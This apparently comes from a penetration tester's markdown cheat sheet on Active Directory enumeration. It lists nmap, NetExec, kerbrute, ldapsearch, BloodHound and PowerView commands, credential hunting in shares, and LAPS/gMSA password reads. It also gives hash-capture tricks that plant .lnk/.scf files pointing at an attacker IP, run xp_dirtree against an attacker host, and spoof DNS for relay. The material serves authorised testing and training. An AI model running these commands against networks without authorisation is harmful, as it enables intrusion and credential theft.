# AD enumeration — without and with credentials

> **What is going on.** Any domain user may read almost the whole directory over LDAP — by design, not a bug. Enumeration means downloading that database (users, groups, computers, ACLs, policies) and the shares everyone can read, then looking for mistakes in it; BloodHound does exactly this and draws the result as a graph. Without a user you depend on leftovers: anonymous or guest sessions, and the fact that Kerberos answers differently for valid usernames. Background: [00-concepts.md §1](00-concepts.md#1-the-pieces), [§3](00-concepts.md#3-authorisation-everything-is-an-object-with-an-acl).

Variables: see [00-methodology.md](00-methodology.md). `nxc` = NetExec (same syntax as CrackMapExec).

## 1. Network and names

```bash
nmap -Pn -sC -sV -p- --min-rate 3000 -oA dc $DC
nmap -Pn -p 53,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389 -sV $DC
nxc smb $DC                         # hostname, domain, OS, signing, SMBv1
nxc smb 10.10.10.0/24               # sweep: every Windows host + signing status
nxc smb 10.10.10.0/24 --gen-relay-list relay.txt     # hosts WITHOUT signing = relay targets
dig @$DC $DOM any; dig @$DC _ldap._tcp.dc._msdcs.$DOM SRV; dig axfr $DOM @$DC
```

DC fingerprint: 53 + 88 + 389 + 445 (+ 3268 global catalog). 5985 = WinRM shell. 1433 = MSSQL. 2049 = NFS. 9389 = AD Web Services.

## 2. Anonymous / guest access

```bash
nxc smb $DC -u '' -p '' --shares            # null session
nxc smb $DC -u 'guest' -p '' --shares       # guest
nxc smb $DC -u '' -p '' --users --pass-pol
nxc smb $DC -u guest -p '' --rid-brute 10000      # RID cycling → every user/group/computer name
smbclient -N -L //$DC
rpcclient -U '' -N $DC -c 'enumdomusers; enumdomgroups; querydominfo; getdompwinfo'
enum4linux-ng -A $DC
ldapsearch -x -H ldap://$DC -s base namingcontexts
ldapsearch -x -H ldap://$DC -b "DC=corp,DC=local" '(objectClass=user)' sAMAccountName description
nxc ldap $DC -u '' -p '' --users
```

## 3. Usernames when nothing is anonymous

```bash
kerbrute userenum -d $DOM --dc $DC ~/SecLists/Usernames/xato-net-10-million-usernames.txt
kerbrute userenum -d $DOM --dc $DC names.txt         # KDC answers differently for valid users, no lockout
# build candidates from people names found on the web app / documents:
#   john.doe  jdoe  doej  john  j.doe  johnd  doe.john   (username-anarchy does this)
exiftool *.pdf *.docx | grep -iE 'author|creator|last modified'
```

Service/default accounts worth trying: `administrator`, `guest`, `krbtgt` (exists), `svc_*`, `sql*`, `backup`, `helpdesk`, `test`.

## 4. Shares

```bash
nxc smb $DC -u $U -p "$P" --shares
nxc smb $DC -u $U -p "$P" -M spider_plus -o DOWNLOAD_FLAG=True     # index (and fetch) everything readable
smbclient //$DC/SYSVOL -U "$DOM/$U%$P" -c 'recurse; prompt; mget *'
smbmap -H $DC -u $U -p "$P" -r --depth 5
# worth grepping after download
grep -rniE 'password|passwd|pwd|cpassword|secret|connectionstring|net use|cred' . 2>/dev/null | head -50
gpp-decrypt '<cpassword value from Groups.xml>'                     # GPP: AES key is public
nxc smb $DC -u $U -p "$P" -M gpp_password -M gpp_autologin
```

Look for: `Groups.xml`, `*.ps1`/`*.bat`/`*.vbs` logon scripts, `unattend.xml`, `web.config`, `*.kdbx`, `*.vhdx`/backups (SAM+SYSTEM inside), `.ssh`, PuTTY/WinSCP/mRemoteNG configs, `.config`, Excel/Word with macros or passwords.
Writable share → drop a `.lnk` / `.scf` / `.url` / `desktop.ini` pointing at your IP to capture NetNTLMv2 when someone browses it (`nxc smb … -M slinky`).

## 5. With a credential — the standard sweep

```bash
nxc smb $DC -u $U -p "$P" --users --groups --pass-pol --loggedon-users --sessions
nxc ldap $DC -u $U -p "$P" --users --active-users --admin-count --password-not-required --trusted-for-delegation
nxc ldap $DC -u $U -p "$P" -M get-desc-users          # passwords in description
nxc ldap $DC -u $U -p "$P" -M maq                     # MachineAccountQuota
nxc ldap $DC -u $U -p "$P" -M laps                    # readable LAPS passwords
nxc ldap $DC -u $U -p "$P" --gmsa                     # readable gMSA passwords
nxc ldap $DC -u $U -p "$P" -M adcs                    # CA + templates present?
nxc smb  10.10.10.0/24 -u $U -p "$P"                  # where is it valid / local admin (Pwn3d!)
nxc winrm 10.10.10.0/24 -u $U -p "$P"
nxc mssql 10.10.10.0/24 -u $U -p "$P"
nxc rdp  10.10.10.0/24 -u $U -p "$P"
# pass a hash instead of a password everywhere: -H $H      Kerberos: -k (uses KRB5CCNAME)
```

**BloodHound**

```bash
bloodhound-python -d $DOM -u $U -p "$P" -ns $DC -c All --zip          # legacy BloodHound
bloodhound-ce-python -d $DOM -u $U -p "$P" -ns $DC -c All --zip       # BloodHound CE format
nxc ldap $DC -u $U -p "$P" --bloodhound --collection All --dns-server $DC
rusthound-ce -d $DOM -u $U -p "$P" -i $DC -z
# from Windows: .\SharpHound.exe -c All --zipfilename loot.zip
```

Queries to run every time: owned principal → *Outbound Object Control* (first-degree **and** group-delegated) ·
*Shortest Paths to Domain Admins from Owned* · *Kerberoastable* · *AS-REP roastable* · *Unconstrained delegation* ·
*Principals with DCSync rights* · users with `admincount` · computers where Domain Users are local admin.

**LDAP by hand** (when collectors fail)

```bash
B="DC=corp,DC=local"; L="ldapsearch -x -H ldap://$DC -D $U@$DOM -w $P -b $B"
$L '(objectClass=user)' sAMAccountName description memberOf userAccountControl pwdLastSet
$L '(&(objectCategory=person)(servicePrincipalName=*))' sAMAccountName servicePrincipalName            # kerberoastable
$L '(userAccountControl:1.2.840.113556.1.4.803:=4194304)' sAMAccountName                               # no preauth
$L '(userAccountControl:1.2.840.113556.1.4.803:=524288)' sAMAccountName                                # unconstrained
$L '(msDS-AllowedToDelegateTo=*)' sAMAccountName msDS-AllowedToDelegateTo                              # constrained
$L '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)' sAMAccountName                                       # RBCD set
$L '(objectClass=computer)' dNSHostName operatingSystem ms-Mcs-AdmPwd msLAPS-Password
$L '(objectClass=groupPolicyContainer)' displayName gPCFileSysPath
$L '(objectClass=trustedDomain)' name trustDirection trustAttributes
$L '(adminCount=1)' sAMAccountName
ldapdomaindump -u "$DOM\\$U" -p "$P" $DC -o ldd/          # HTML/grep-able dump of everything
```

`userAccountControl` bits: 2 disabled · 32 PASSWD_NOTREQD · 512 normal · 4096 workstation · 8192 DC · 65536 pwd never expires ·
524288 unconstrained delegation · 4194304 no Kerberos preauth · 16777216 trusted-to-auth-for-delegation.

## 6. From a Windows shell (no tools needed first)

```powershell
whoami /all;  net user /domain;  net user <u> /domain;  net group "Domain Admins" /domain
net group /domain;  net accounts /domain;  nltest /dclist:$env:USERDOMAIN;  nltest /domain_trusts
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
([adsisearcher]"(servicePrincipalName=*)").FindAll() | % { $_.Properties.samaccountname }
Get-ADUser -Filter * -Properties Description,MemberOf | ? Description      # AD module if present
# PowerView
Get-DomainUser -SPN;  Get-DomainUser -PreauthNotRequired;  Get-DomainComputer -Unconstrained
Find-InterestingDomainAcl -ResolveGUIDs | ? IdentityReferenceName -match "<you|your group>"
Get-DomainObjectAcl -Identity <target> -ResolveGUIDs | ? ActiveDirectoryRights -match "GenericAll|Write|Owner"
Find-LocalAdminAccess;  Get-NetSession;  Get-DomainGPO;  Find-DomainShare -CheckShareAccess
```

## 7. Other things to enumerate once

- **MSSQL**: `mssqlclient.py $DOM/$U:"$P"@$T -windows-auth` → `enum_links`, `enum_impersonate`, `xp_cmdshell`, `xp_dirtree \\ATT\x` (hash capture).
- **DNS**: `adidnsdump -u "$DOM\\$U" -p "$P" $DC` (all records); authenticated users can usually **add** records (`dnstool.py`) → spoof a name for relay.
- **Trusts**: `nxc ldap $DC -u $U -p "$P" -M enum_trusts`.
- **Deleted objects**: `Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects -Properties *`.
- **Pre-2000 computers**: `nxc ldap $DC -u $U -p "$P" -M pre2k`.
- **WebDAV / spooler status** (coercion targets): `nxc smb <hosts> -u $U -p "$P" -M webdav -M spooler`.
